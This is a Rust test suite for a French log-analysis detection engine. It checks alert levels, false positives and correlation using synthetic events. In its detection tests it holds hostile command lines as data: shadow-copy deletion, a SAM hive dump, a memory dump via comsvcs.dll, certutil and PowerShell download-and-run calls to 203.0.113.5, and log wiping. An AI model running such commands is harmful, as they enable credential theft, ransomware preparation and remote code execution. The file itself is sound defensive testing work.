//! Essais du moteur, sans réseau : on lui donne des événements et on regarde
//! ce qu'il signale… et surtout ce qu'il ne signale pas.

use super::*;
use nexlog_commun::EtatAgent;

/// Un mercredi ordinaire.
fn a(jour: u32, h: u32, m: u32, s: u32) -> i64 {
    let d = jiff::civil::date(2026, 12, jour as i8).at(h as i8, m as i8, s as i8, 0);
    d.to_zoned(jiff::tz::TimeZone::system()).unwrap().timestamp().as_millisecond()
}

struct Banc {
    m: Moteur,
    pos: u64,
}

impl Banc {
    fn nouveau() -> Banc {
        let mut c = Connection::open_in_memory().unwrap();
        base::migrer(&mut c).unwrap();
        base::ecrire_reglage(&c, "courriel_entreprise", "gerant@exemple.fr").unwrap();
        base::ecrire_reglage(&c, "courriel_prestataire", "support@exemple.fr").unwrap();
        for (i, (nom, role)) in [("PC-COMPTA", "poste"), ("SRV-FICHIERS", "serveur"), ("PC-ACCUEIL", "poste"), ("PC-ATELIER", "poste")].iter().enumerate() {
            let e = EtatAgent { nom: nom.to_string(), role: role.to_string(), ..Default::default() };
            // Installées depuis un mois : la période d'apprentissage est finie.
            enregistrer_agent(&c, &format!("m{i}"), &e, "", &format!("x{i}"), 0, a(1, 8, 0, 0) - 20 * JOUR).unwrap();
        }
        let p = regles::charger(None);
        assert!(p.erreurs.is_empty(), "{:?}", p.erreurs);
        let mut m = Moteur::nouveau(c, p).unwrap();
        for x in m.agents.values_mut() {
            x.vu = i64::MAX / 2; // ces essais ne portent pas sur les silences
        }
        Banc { m, pos: 0 }
    }
    fn jouer(&mut self, agent: i64, b: EvenementBrut) {
        self.pos += 1;
        let ts = b.ts;
        let b = b.position("essai", self.pos);
        let lot = Lot { v: 1, envoye: ts, etat: None, ev: vec![b] };
        let r = self.m.traiter(agent, "192.168.1.50", lot, ts).unwrap();
        assert_eq!(r.acceptes, 1);
        for x in self.m.agents.values_mut() {
            x.vu = i64::MAX / 2;
        }
    }
    fn tic(&mut self, ts: i64) {
        self.m.tic(ts).unwrap();
    }
    fn alertes(&self) -> Vec<(i64, i64, String, String)> {
        let mut r = self.m.base.prepare("SELECT id,niveau,regle,titre FROM alertes ORDER BY id").unwrap();
        let v = r.query_map([], |l| Ok((l.get(0)?, l.get(1)?, l.get(2)?, l.get(3)?))).unwrap().collect::<Result<_, _>>().unwrap();
        v
    }
    /// Alertes qui dérangent quelqu'un.
    fn a_traiter(&self) -> Vec<(i64, i64, String, String)> {
        self.alertes().into_iter().filter(|x| x.1 > VERT).collect()
    }
    fn courriels(&self) -> Vec<(String, String)> {
        let mut r = self.m.base.prepare("SELECT genre,destinataire FROM courriels ORDER BY id").unwrap();
        let v = r.query_map([], |l| Ok((l.get(0)?, l.get(1)?))).unwrap().collect::<Result<_, _>>().unwrap();
        v
    }
    fn ecartes(&self) -> Vec<(String, String)> {
        let mut r = self.m.base.prepare("SELECT regle,motif FROM signaux WHERE alerte IS NULL ORDER BY id").unwrap();
        let v = r.query_map([], |l| Ok((l.get(0)?, l.get(1)?))).unwrap().collect::<Result<_, _>>().unwrap();
        v
    }
}

fn echec(ts: i64, compte: &str, ip: &str, mode: &str) -> EvenementBrut<'static> {
    EvenementBrut::nouveau(Source::Windows, ts)
        .origine("Security")
        .code(4625)
        .champ("TargetUserName", compte.to_string())
        .champ("IpAddress", ip.to_string())
        .champ("LogonType", mode.to_string())
        .champ("SubStatus", "0xc000006a")
}
fn succes(ts: i64, compte: &str, ip: &str, mode: &str) -> EvenementBrut<'static> {
    EvenementBrut::nouveau(Source::Windows, ts)
        .origine("Security")
        .code(4624)
        .champ("TargetUserName", compte.to_string())
        .champ("IpAddress", ip.to_string())
        .champ("LogonType", mode.to_string())
}
fn linux(ts: i64, prog: &'static str, m: &str) -> EvenementBrut<'static> {
    EvenementBrut::nouveau(Source::Journal, ts).origine(prog).message(m.to_string())
}
fn programme(ts: i64, compte: &str, parent: &str, image: &str, commande: &str) -> EvenementBrut<'static> {
    EvenementBrut::nouveau(Source::Windows, ts)
        .origine("Security")
        .code(4688)
        .champ("SubjectUserName", compte.to_string())
        .champ("ParentProcessName", parent.to_string())
        .champ("NewProcessName", image.to_string())
        .champ("CommandLine", commande.to_string())
}
fn win(ts: i64, canal: &'static str, code: u32, champs: &[(&'static str, &str)]) -> EvenementBrut<'static> {
    let mut b = EvenementBrut::nouveau(Source::Windows, ts).origine(canal).code(code);
    for (c, v) in champs {
        b.donnees.mettre(*c, v.to_string());
    }
    b
}

// ───────────────────────────── Règles ─────────────────────────────

#[test]
fn toutes_les_regles_sont_valides() {
    let p = regles::charger(None);
    assert!(p.erreurs.is_empty(), "{:#?}", p.erreurs);
    assert!(p.regles.len() >= 48);
    let mut ids: Vec<_> = p.regles.iter().map(|r| r.id.clone()).collect();
    ids.sort();
    ids.dedup();
    assert_eq!(ids.len(), p.regles.len(), "identifiants en double");
    let v = json!({"machine":"ACCUEIL","compte":"a","cible":"b","ip":"1.2.3.4","nombre":3,"distincts":4,"premier":0,"ts":60000,"commande":"c","service":"s",
        "groupe":"g","fichier":"f","appareil":"u","menace":"m","motif":"x","parent":"p","processus":"r","comptes":"a, b","ips":"1.2.3.4","nb_ips":1,"mode":"distance",
        "etapes":"entrée, dissimulation","machines":"PC, SRV"});
    for r in &p.regles {
        assert!((2..=3).contains(&r.fiche.gestes.len()), "{} : {} gestes", r.id, r.fiche.gestes.len());
        assert!(!r.iso.is_empty() || r.id == REGLE_ESSAI, "{} sans mesure ISO", r.id);
        // Une alerte qui peut être orange doit poser une question à l'entreprise.
        let max = r.score + r.facteurs.iter().map(|f| f.1.max(0)).sum::<i32>();
        let min = r.score + r.facteurs.iter().map(|f| f.1.min(0)).sum::<i32>();
        if min < 70 && max >= 40 && !r.toujours {
            assert!(!r.fiche.question.is_empty() || r.score >= 70, "{} : question manquante", r.id);
        }
        let f = crate::traduction::fiche(r, &v);
        for t in [&f.titre, &f.question, &f.passe, &f.pourquoi, &f.expert].into_iter().chain(&f.gestes) {
            assert!(!t.contains('{') && !t.contains("[["), "{} : repère mal écrit dans « {t} »", r.id);
            assert!(!t.contains("inconnu ") || r.id.starts_with("NX-SYS"), "{} : repère inconnu dans « {t} »", r.id);
            // Le nom d'une machine peut commencer par une voyelle.
            assert!(!t.contains(" de ACCUEIL") && !t.contains(" que ACCUEIL"), "{} : « {t} »", r.id);
            // Charte v2.0 : pas de jargon au premier niveau, pas de promesse de conformité.
            for interdit in ["force brute", "endpoint", "payload", "SIEM", "conforme", "malware", "IOC", "brute"] {
                assert!(!t.contains(interdit), "{} : « {interdit} » dans « {t} »", r.id);
            }
        }
    }
}

#[test]
fn regle_sigma_publique_sans_bloc_nexlog() {
    let y = r#"
title: Suspicious Whoami Execution
id: 8de1cbe8-d6f5-496d-8237-5f44a721c7a0
logsource: {category: process_creation, product: windows}
detection:
  selection_img:
    - Image|endswith: '\whoami.exe'
    - OriginalFileName: whoami.exe
  filter:
    ParentImage|endswith: '\cmd.exe'
  condition: selection_img and not filter
level: high
tags: [attack.discovery, attack.t1033]
"#;
    let r = regles::lire_regle(y, false).unwrap();
    assert_eq!((r.score, r.tactique), (75, Tactique::Reconnaissance));
    assert_eq!(r.actions, vec![Action::ProgrammeLance]);
    let essai = |parent: &str| {
        let b = programme(0, "paul", parent, "C:\\Windows\\System32\\whoami.exe", "whoami /all");
        let mut e = Evenement::depuis(b, 1, "PC");
        normaliser::normaliser(&mut e, Source::Windows);
        r.concerne(&e)
    };
    assert!(essai("C:\\Windows\\explorer.exe"));
    assert!(!essai("C:\\Windows\\System32\\cmd.exe"));
}

#[test]
fn erreurs_de_regle_expliquees() {
    let e = |y: &str| regles::lire_regle(y, false).unwrap_err();
    assert!(e("title: x").contains("« id »"));
    assert!(e("id: a\ntitle: b\ndetection:\n  s: {action: connexion_ko}\n  condition: s").contains("action inconnue"));
    assert!(e("id: a\ntitle: b\ndetection:\n  s: {action: connexion_ok}\n  condition: s and t").contains("sélection inconnue"));
    assert!(e("id: a\ntitle: b\ndetection:\n  s: {action: connexion_ok}\n  condition: s\nnexlog: {scor: 3}").contains("inconnu"));
    assert!(e("id: a\ntitle: [").contains("YAML"));
}

// ───────────────────────────── Mots de passe ─────────────────────────────

#[test]
fn faute_de_frappe_aucune_alerte() {
    let mut b = Banc::nouveau();
    for j in 1..=3 {
        b.jouer(1, succes(a(j, 8, 30, 0), "lea", "", "2"));
    }
    // Lundi matin : cinq erreurs, puis le bon mot de passe.
    for k in 0..5 {
        b.jouer(1, echec(a(7, 8, 31, k * 5), "lea", "", "2"));
    }
    b.jouer(1, succes(a(7, 8, 32, 0), "lea", "", "2"));
    b.tic(a(7, 8, 40, 0));
    assert!(b.a_traiter().is_empty(), "{:?}", b.alertes());
}

#[test]
fn appareil_inconnu_qui_insiste_donne_une_question() {
    let mut b = Banc::nouveau();
    for k in 0..14 {
        b.jouer(2, echec(a(9, 14, 0, k * 4), "lea", "192.168.1.77", "3"));
    }
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "{l:?}");
    assert_eq!((l[0].1, l[0].2.as_str()), (ORANGE, "NX-CON-01"));
    assert_eq!(b.courriels(), vec![("question".to_string(), "gerant@exemple.fr".to_string())]);
}

#[test]
fn mot_de_passe_perime_sur_un_appareil_connu_reste_vert() {
    let mut b = Banc::nouveau();
    for j in 1..=4 {
        b.jouer(2, succes(a(j, 9, 0, 0), "lea", "192.168.1.30", "3"));
    }
    for k in 0..30 {
        b.jouer(2, echec(a(9, 14, k / 6, (k % 6) * 10), "lea", "192.168.1.30", "3"));
    }
    assert!(b.a_traiter().is_empty(), "{:?}", b.alertes());
}

#[test]
fn mot_de_passe_devine_depuis_internet_est_rouge() {
    let mut b = Banc::nouveau();
    for k in 0..12 {
        b.jouer(2, linux(a(9, 3, 0, k * 3), "sshd-session", "Failed password for paul from 203.0.113.50 port 4000 ssh2"));
    }
    b.jouer(2, linux(a(9, 3, 1, 0), "sshd-session", "Accepted password for paul from 203.0.113.50 port 4000 ssh2"));
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "une seule alerte attendue : {l:?}");
    assert_eq!((l[0].1, l[0].2.as_str()), (ROUGE, "NX-CON-03"), "{l:?}");
    // Rouge : l'entreprise ET le prestataire, sans la question devenue inutile.
    let c = b.courriels();
    assert!(c.contains(&("consigne".into(), "gerant@exemple.fr".into())));
    assert!(c.contains(&("dossier".into(), "support@exemple.fr".into())));
    assert!(!c.iter().any(|x| x.0 == "question"), "{c:?}");
}

#[test]
fn bruit_d_internet_une_seule_alerte() {
    let mut b = Banc::nouveau();
    // 600 essais depuis 60 adresses, sur des comptes inexistants et sur root.
    for k in 0..600u32 {
        let ip = format!("203.0.{}.{}", 100 + k % 6, 1 + k % 60);
        let c = if k % 3 == 0 { "root" } else { "invalid user test" };
        b.jouer(2, linux(a(9, 2, 0, 0) + k as i64 * 4000, "sshd-session", &format!("Failed password for {c} from {ip} port 4000 ssh2")));
    }
    b.tic(a(9, 3, 0, 0));
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "{l:?}");
    assert_eq!((l[0].1, l[0].2.as_str()), (ORANGE, "NX-CON-08"));
    let n: i64 = b.m.base.query_row("SELECT nombre FROM signaux WHERE alerte IS NOT NULL AND regle='NX-CON-08'", [], |l| l.get(0)).unwrap();
    assert_eq!(n, 600, "toutes les tentatives doivent être comptées");
}

#[test]
fn serveur_ssh_par_cle_seulement_ignore_les_robots() {
    let mut b = Banc::nouveau();
    for k in 0..200 {
        b.jouer(2, linux(a(9, 2, 0, 0) + k * 2000, "sshd-session", "Connection closed by invalid user admin 203.0.113.9 port 40022 [preauth]"));
    }
    assert!(b.alertes().is_empty());
}

#[test]
fn plusieurs_comptes_essayes_depuis_un_poste() {
    let mut b = Banc::nouveau();
    for (k, c) in ["lea", "paul", "marc", "sofia", "karim", "julie", "nina"].iter().enumerate() {
        b.jouer(2, echec(a(9, 15, 0, k as u32 * 6), c, "192.168.1.44", "3"));
    }
    let l = b.a_traiter();
    assert_eq!((l.len(), l[0].2.as_str()), (1, "NX-CON-02"), "{l:?}");
}

// ───────────────────────────── Habitudes ─────────────────────────────

#[test]
fn travail_de_nuit_apprend_puis_se_tait() {
    let mut b = Banc::nouveau();
    b.jouer(1, succes(a(7, 23, 10, 0), "marc", "", "2"));
    assert_eq!(b.a_traiter().len(), 1);
    // L'entreprise répond « Oui, c'est nous ».
    let id = b.a_traiter()[0].0;
    b.m.confirmer_habitudes(id).unwrap();
    b.m.base.execute("UPDATE alertes SET statut='resolue', close=?1", [a(7, 23, 20, 0)]).unwrap();
    b.m.recharger(a(7, 23, 20, 0)).unwrap();
    for j in 8..=11 {
        b.jouer(1, succes(a(j, 23, 5, 0), "marc", "", "2"));
    }
    assert_eq!(b.a_traiter().len(), 1, "plus aucune question après confirmation");
}

#[test]
fn un_pirate_ne_devient_pas_habituel_en_revenant() {
    let mut b = Banc::nouveau();
    for j in 7..=12 {
        b.jouer(2, linux(a(j, 14, 0, 0), "sshd", "Accepted password for paul from 203.0.113.80 port 4 ssh2"));
        b.tic(a(j, 14, 5, 0));
    }
    let confirmee: i64 = b.m.base.query_row("SELECT COUNT(*) FROM habitudes WHERE genre='connexion' AND confirmee=1", [], |l| l.get(0)).unwrap();
    assert_eq!(confirmee, 0, "l'alerte est restée ouverte : rien ne doit être appris");
    assert_eq!(b.a_traiter().len(), 1, "une seule alerte, toujours la même");
}

// ───────────────────────────── Annulations et contexte ─────────────────────────────

#[test]
fn antivirus_qui_se_met_a_jour() {
    let mut b = Banc::nouveau();
    b.jouer(1, win(a(9, 10, 0, 0), "Defender", 5001, &[]));
    b.jouer(1, win(a(9, 10, 0, 40), "Defender", 5000, &[]));
    b.tic(a(9, 10, 30, 0));
    assert!(b.alertes().is_empty());
    assert_eq!(b.ecartes(), vec![("NX-PRO-02".to_string(), "L'antivirus s'est réactivé tout seul en moins de 5 minutes.".to_string())]);
}

#[test]
fn antivirus_reste_coupe() {
    let mut b = Banc::nouveau();
    b.jouer(1, win(a(9, 10, 0, 0), "Defender", 5001, &[]));
    b.tic(a(9, 10, 4, 0));
    assert!(b.alertes().is_empty(), "trop tôt pour déranger quelqu'un");
    b.tic(a(9, 10, 6, 0));
    assert_eq!(b.a_traiter()[0].2, "NX-PRO-02");
}

#[test]
fn extinction_normale_ne_declenche_rien() {
    let mut b = Banc::nouveau();
    for (k, u) in ["ufw", "rsyslog", "auditd", "fail2ban"].iter().enumerate() {
        b.jouer(2, linux(a(9, 18, 0, k as u32), "systemd", &format!("Stopped {u}.service - Quelque chose.")));
    }
    b.jouer(2, EvenementBrut::nouveau(Source::Agent, a(9, 18, 0, 6)).origine("arret_machine"));
    b.tic(a(9, 18, 30, 0));
    assert!(b.alertes().is_empty(), "{:?}", b.alertes());
}

#[test]
fn mise_a_jour_linux_ne_declenche_rien() {
    let mut b = Banc::nouveau();
    b.jouer(2, linux(a(9, 6, 30, 0), "systemd", "Starting apt-daily-upgrade.service - Daily apt upgrade and clean activities..."));
    for (f, g) in [("/etc/systemd/system/x.service", "services"), ("/etc/cron.d/php", "tâches automatiques"), ("/etc/pam.d/common-auth", "authentification")] {
        let e = EvenementBrut::nouveau(Source::Integrite, a(9, 6, 32, 0)).champ("type", "fichier").champ("fichier", f).champ("categorie", g).champ("changement", "contenu").champ("maj", "oui");
        b.jouer(2, e);
    }
    b.jouer(2, linux(a(9, 6, 32, 5), "useradd", "new user: name=_chrony, UID=112, GID=118, home=/var/lib/chrony, shell=/usr/sbin/nologin, from=none"));
    b.tic(a(9, 7, 30, 0));
    assert!(b.a_traiter().is_empty(), "{:?}", b.alertes());
}

// ───────────────────────────── Attaques Windows ─────────────────────────────

#[test]
fn commandes_dangereuses() {
    let cas: &[(&str, &str, &str, &str)] = &[
        ("NX-PRO-10", "cmd.exe", "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe Delete Shadows /All /Quiet"),
        ("NX-PRO-10", "cmd.exe", "C:\\Windows\\System32\\wbem\\WMIC.exe", "wmic shadowcopy delete /nointeractive"),
        ("NX-PRO-10", "cmd.exe", "C:\\Windows\\System32\\bcdedit.exe", "bcdedit /set {default} recoveryenabled No"),
        ("NX-PRG-06", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "C:\\Windows\\System32\\cmd.exe", "cmd /c start x"),
        ("NX-PRG-10", "cmd.exe", "C:\\Windows\\System32\\reg.exe", "reg save HKLM\\SAM C:\\sam.hiv"),
        ("NX-PRG-10", "cmd.exe", "C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\windows\\System32\\comsvcs.dll, MiniDump 624 C:\\temp\\x.dmp full"),
        ("NX-PRG-07", "explorer.exe", "C:\\Windows\\System32\\certutil.exe", "certutil -urlcache -split -f http://203.0.113.5/a.exe a.exe"),
        ("NX-PRG-07", "explorer.exe", "C:\\Windows\\System32\\mshta.exe", "mshta https://exemple.test/a.hta"),
        ("NX-PRG-05", "explorer.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAGMAbABpAGUAbgB0ACkA"),
        ("NX-PRG-05", "explorer.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')"),
    ];
    for (regle, parent, image, cmd) in cas {
        let mut b = Banc::nouveau();
        b.jouer(1, programme(a(9, 11, 0, 0), "lea", parent, image, cmd));
        let l = b.a_traiter();
        assert!(l.iter().any(|x| x.2 == *regle && x.1 == ROUGE), "{cmd} : attendu {regle} rouge, obtenu {l:?}");
    }
}

#[test]
fn commandes_ordinaires() {
    let cas: &[(&str, &str, &str)] = &[
        ("explorer.exe", "C:\\Windows\\System32\\cmd.exe", "cmd.exe"),
        ("explorer.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -ExecutionPolicy Bypass -File C:\\Outils\\sauvegarde.ps1"),
        ("svchost.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -NoProfile -Command Get-Service"),
        ("cmd.exe", "C:\\Windows\\System32\\vssadmin.exe", "vssadmin list shadows"),
        ("cmd.exe", "C:\\Windows\\System32\\certutil.exe", "certutil -hashfile fichier.iso SHA256"),
        ("cmd.exe", "C:\\Windows\\System32\\reg.exe", "reg query HKLM\\SOFTWARE\\Microsoft"),
        ("explorer.exe", "C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
        ("cmd.exe", "C:\\Windows\\System32\\whoami.exe", "whoami"),
        ("cmd.exe", "C:\\Windows\\System32\\ipconfig.exe", "ipconfig /all"),
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "C:\\Windows\\splwow64.exe", "splwow64.exe 8192"),
    ];
    let mut b = Banc::nouveau();
    for (i, (parent, image, cmd)) in cas.iter().enumerate() {
        b.jouer(1, programme(a(9, 11, i as u32, 0), "lea", parent, image, cmd));
    }
    assert!(b.a_traiter().is_empty(), "{:?}", b.a_traiter());
}

#[test]
fn services_legitimes_et_suspects() {
    let mut b = Banc::nouveau();
    for (k, (s, p)) in [
        ("GoogleUpdaterService132.0", "\"C:\\Program Files (x86)\\Google\\GoogleUpdater\\132.0\\updater.exe\" --system"),
        ("MpKslDrv", "C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\{1}\\MpKslDrv.sys"),
        ("Mellanox", "\\SystemRoot\\System32\\drivers\\mlx5.sys"),
        ("TeamViewer", "\"C:\\Program Files\\TeamViewer\\TeamViewer_Service.exe\""),
    ]
    .iter()
    .enumerate()
    {
        b.jouer(1, win(a(9, 10, k as u32, 0), "System", 7045, &[("ServiceName", s), ("ImagePath", p)]));
    }
    assert!(b.a_traiter().is_empty(), "{:?}", b.a_traiter());
    b.jouer(1, win(a(9, 11, 0, 0), "Security", 4697, &[("ServiceName", "xkcd"), ("ServiceFileName", "%COMSPEC% /b /c start /b /min powershell -nop"), ("SubjectUserName", "lea")]));
    b.jouer(1, win(a(9, 11, 0, 1), "System", 7045, &[("ServiceName", "xkcd"), ("ImagePath", "%COMSPEC% /b /c start /b /min powershell -nop")]));
    let l = b.a_traiter();
    assert_eq!((l.len(), l[0].1, l[0].2.as_str()), (1, ROUGE, "NX-PRG-01"), "{l:?}");
    let n: i64 = b.m.base.query_row("SELECT SUM(nombre) FROM signaux WHERE regle='NX-PRG-01'", [], |l| l.get(0)).unwrap();
    assert_eq!(n, 1, "4697 et 7045 décrivent le même service");
}

// ───────────────────────────── Corrélation ─────────────────────────────

#[test]
fn plusieurs_etapes_une_seule_alerte_rouge() {
    let mut b = Banc::nouveau();
    b.jouer(2, linux(a(9, 3, 0, 0), "sshd", "Accepted password for paul from 203.0.113.50 port 4000 ssh2"));
    b.jouer(2, linux(a(9, 3, 2, 0), "useradd", "new user: name=support2, UID=1005, GID=1005, home=/home/support2, shell=/bin/bash, from=/dev/pts/0"));
    b.jouer(2, linux(a(9, 3, 2, 30), "usermod", "add 'support2' to group 'sudo'"));
    b.jouer(2, linux(a(9, 3, 5, 0), "sudo", "paul : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/rm -rf /var/log/auth.log"));
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "tout doit se rejoindre : {l:?}");
    assert_eq!((l[0].1, l[0].2.as_str()), (ROUGE, "NX-COR-01"), "{l:?}");
    assert!(l[0].3.contains("SRV-FICHIERS"));
}

#[test]
fn propagation_sur_trois_machines() {
    let mut b = Banc::nouveau();
    for (k, m) in [1, 3, 4].iter().enumerate() {
        b.jouer(*m, programme(a(9, 13, k as u32 * 3, 0), "lea", "cmd.exe", "C:\\Windows\\System32\\certutil.exe", "certutil -urlcache -f http://203.0.113.5/a a.exe"));
    }
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "{l:?}");
    assert_eq!(l[0].2, "NX-COR-02");
}

#[test]
fn evenements_sans_lien_restent_separes() {
    let mut b = Banc::nouveau();
    // Robots d'Internet sur le serveur, pendant que l'admin crée un compte.
    for k in 0..40 {
        b.jouer(2, linux(a(9, 10, 0, 0) + k * 5000, "sshd", "Failed password for root from 203.0.113.9 port 4 ssh2"));
    }
    b.jouer(2, linux(a(9, 10, 5, 0), "useradd", "new user: name=stagiaire, UID=1010, GID=1010, home=/home/stagiaire, shell=/bin/bash, from=/dev/pts/0"));
    let l = b.a_traiter();
    assert_eq!(l.len(), 2, "{l:?}");
    assert!(l.iter().all(|x| x.1 == ORANGE), "aucun rouge : personne n'est entré ({l:?})");
}

// ───────────────────────────── Exceptions ─────────────────────────────

#[test]
fn intervention_masque_sauf_le_critique() {
    let mut b = Banc::nouveau();
    b.m.base
        .execute(
            "INSERT INTO exceptions(agent,motif,auteur,cree,expire,genre) VALUES(1,'Remplacement du PC','presta',0,?1,'intervention')",
            [a(9, 12, 0, 0)],
        )
        .unwrap();
    b.m.recharger(a(9, 10, 0, 0)).unwrap();
    let compte = |ts| win(ts, "Security", 4720, &[("TargetUserName", "nouveau"), ("SubjectUserName", "presta")]);
    b.jouer(1, compte(a(9, 10, 5, 0)));
    assert!(b.a_traiter().is_empty());
    assert_eq!(b.ecartes()[0].1, "Intervention en cours : Remplacement du PC");
    b.jouer(1, programme(a(9, 10, 6, 0), "lea", "cmd.exe", "C:\\Windows\\System32\\vssadmin.exe", "vssadmin delete shadows /all"));
    assert_eq!(b.a_traiter().len(), 1, "une intervention ne masque jamais une préparation de rançongiciel");
    // Intervention terminée : la même action alerte de nouveau.
    b.tic(a(9, 12, 1, 0));
    b.jouer(1, compte(a(9, 13, 0, 0)));
    assert!(b.a_traiter().iter().any(|x| x.2 == "NX-CPT-01" || x.2 == "NX-COR-01" || x.2 == "NX-PRO-10"));
}

#[test]
fn exception_precise() {
    let mut b = Banc::nouveau();
    b.m.base
        .execute("INSERT INTO exceptions(regle,compte,motif,auteur,cree) VALUES('NX-CON-05','sauvegarde','Sauvegarde de nuit','admin',0)", [])
        .unwrap();
    b.m.recharger(a(9, 1, 0, 0)).unwrap();
    b.jouer(2, linux(a(9, 2, 0, 0), "sshd", "Accepted publickey for sauvegarde from 192.168.1.5 port 4 ssh2"));
    b.jouer(2, linux(a(9, 2, 1, 0), "sshd", "Accepted publickey for paul from 192.168.1.5 port 4 ssh2"));
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "{l:?}");
    assert!(l[0].3.contains("SRV-FICHIERS"));
    let u: i64 = b.m.base.query_row("SELECT utilisations FROM exceptions", [], |l| l.get(0)).unwrap();
    assert_eq!(u, 1);
}

// ───────────────────────────── Fiabilité ─────────────────────────────

#[test]
fn un_lot_renvoye_n_est_pas_compte_deux_fois() {
    let mut b = Banc::nouveau();
    let lot = || Lot {
        v: 1,
        envoye: a(9, 10, 0, 0),
        etat: None,
        ev: (1..=5).map(|k| linux(a(9, 10, 0, 0), "sshd", "Failed password for x from 10.0.0.1 port 1 ssh2").position("journal-a", k)).collect(),
    };
    let r = b.m.traiter(2, "", lot(), a(9, 10, 0, 0)).unwrap();
    assert_eq!((r.acceptes, r.doublons), (5, 0));
    let r = b.m.traiter(2, "", lot(), a(9, 10, 0, 1)).unwrap();
    assert_eq!((r.acceptes, r.doublons), (0, 5));
    // Un nouveau journal (machine réinstallée) repart de 1 et doit être accepté.
    let mut l = lot();
    l.ev.iter_mut().for_each(|e| e.epoque = "journal-b".into());
    assert_eq!(b.m.traiter(2, "", l, a(9, 10, 0, 2)).unwrap().acceptes, 5);
}

#[test]
fn horloge_decalee_corrigee() {
    let mut b = Banc::nouveau();
    // La machine retarde de 2 heures : l'événement doit être daté à la bonne heure.
    let vrai = a(9, 10, 0, 0);
    let faux = vrai - 2 * HEURE;
    let lot = Lot { v: 1, envoye: faux, etat: None, ev: vec![linux(faux - 1000, "sshd", "Accepted password for lea from 10.0.0.2 port 1 ssh2").position("j", 1)] };
    b.m.traiter(2, "", lot, vrai).unwrap();
    let ts: i64 = b.m.base.query_row("SELECT ts FROM evenements", [], |l| l.get(0)).unwrap();
    assert_eq!(ts, vrai - 1000);
}

#[test]
fn redemarrage_en_pleine_attaque() {
    let mut b = Banc::nouveau();
    for k in 0..8 {
        b.jouer(2, echec(a(9, 14, 0, k), "lea", "192.168.1.77", "3"));
    }
    assert!(b.a_traiter().is_empty());
    // Le serveur redémarre : il doit se souvenir des 8 premiers essais.
    let c = std::mem::replace(&mut b.m.base, Connection::open_in_memory().unwrap());
    let mut m = Moteur::nouveau(c, regles::charger(None)).unwrap();
    assert_eq!(m.rejouer(a(9, 14, 1, 0)).unwrap(), 8);
    b.m = m;
    for k in 10..13 {
        b.jouer(2, echec(a(9, 14, 0, k), "lea", "192.168.1.77", "3"));
    }
    assert_eq!(b.a_traiter().len(), 1);
}

#[test]
fn serveur_muet_et_poste_eteint() {
    let mut b = Banc::nouveau();
    let t = a(9, 10, 0, 0);
    for x in b.m.agents.values_mut() {
        x.vu = t;
    }
    b.tic(t + 11 * MINUTE);
    let l = b.a_traiter();
    assert_eq!(l.len(), 1, "seul le serveur inquiète : {l:?}");
    assert_eq!(l[0].2, "NX-PRO-09");
    b.tic(t + 30 * MINUTE);
    assert_eq!(b.a_traiter().len(), 1, "pas de répétition");
}

#[test]
fn escalade_sans_reponse() {
    let mut b = Banc::nouveau();
    b.jouer(1, win(a(9, 10, 0, 0), "Security", 4720, &[("TargetUserName", "x"), ("SubjectUserName", "lea")]));
    b.tic(a(9, 13, 0, 0));
    assert!(!b.courriels().iter().any(|c| c.0 == "dossier"));
    b.tic(a(9, 14, 1, 0));
    assert!(b.courriels().iter().any(|c| c.0 == "dossier"), "sans réponse sous 4 h, le prestataire est prévenu");
    b.tic(a(9, 15, 0, 0));
    assert_eq!(b.courriels().iter().filter(|c| c.0 == "dossier").count(), 1);
}

#[test]
fn machines_clonees_et_reinstallees() {
    let mut c = Connection::open_in_memory().unwrap();
    base::migrer(&mut c).unwrap();
    let t = a(16, 10, 0, 0);
    let poser = |nom: &str, empreinte: &str, t: i64| {
        let e = EtatAgent { nom: nom.into(), ..Default::default() };
        enregistrer_agent(&c, "meme-disque", &e, "", empreinte, 0, t).unwrap()
    };
    let modele = poser("VM-1", "a", t);
    let copie = poser("VM-2", "b", t + 60_000);
    assert_ne!(modele, copie, "deux copies d'une même machine virtuelle sont deux machines");
    assert_eq!(poser("vm-2", "c", t + 120_000), copie, "réinstallée, la copie garde sa ligne");
    assert_eq!(poser("VM-1", "d", t + 180_000), modele);
    // Renommée puis réinstallée longtemps après : c'est toujours la même.
    assert_eq!(poser("SRV-NOUVEAU", "e", t + 30 * JOUR), modele);
}

#[test]
fn notre_mise_a_jour_ne_derange_pas() {
    let service_change = |ts| {
        EvenementBrut::nouveau(Source::Integrite, ts)
            .champ("type", "fichier")
            .champ("fichier", "/etc/systemd/system/nexlog-agent.service")
            .champ("categorie", "services")
            .champ("changement", "contenu")
    };
    // Une nouvelle version de l'agent s'annonce, puis son service a changé.
    let mut b = Banc::nouveau();
    let t = a(9, 10, 0, 0);
    let etat = EtatAgent { nom: "SRV-FICHIERS".into(), version: "9.9.9".into(), ..Default::default() };
    b.m.traiter(2, "192.168.1.50", Lot { v: 1, envoye: t, etat: Some(etat), ev: vec![] }, t).unwrap();
    b.jouer(2, service_change(t + 5_000));
    b.tic(t + 10 * MINUTE);
    assert!(b.a_traiter().is_empty(), "{:?}", b.a_traiter());
    // Le même changement, sans mise à jour : quelqu'un touche à la surveillance.
    let mut b = Banc::nouveau();
    b.jouer(2, service_change(t));
    b.tic(t + 10 * MINUTE);
    assert_eq!(b.a_traiter().len(), 1);
}

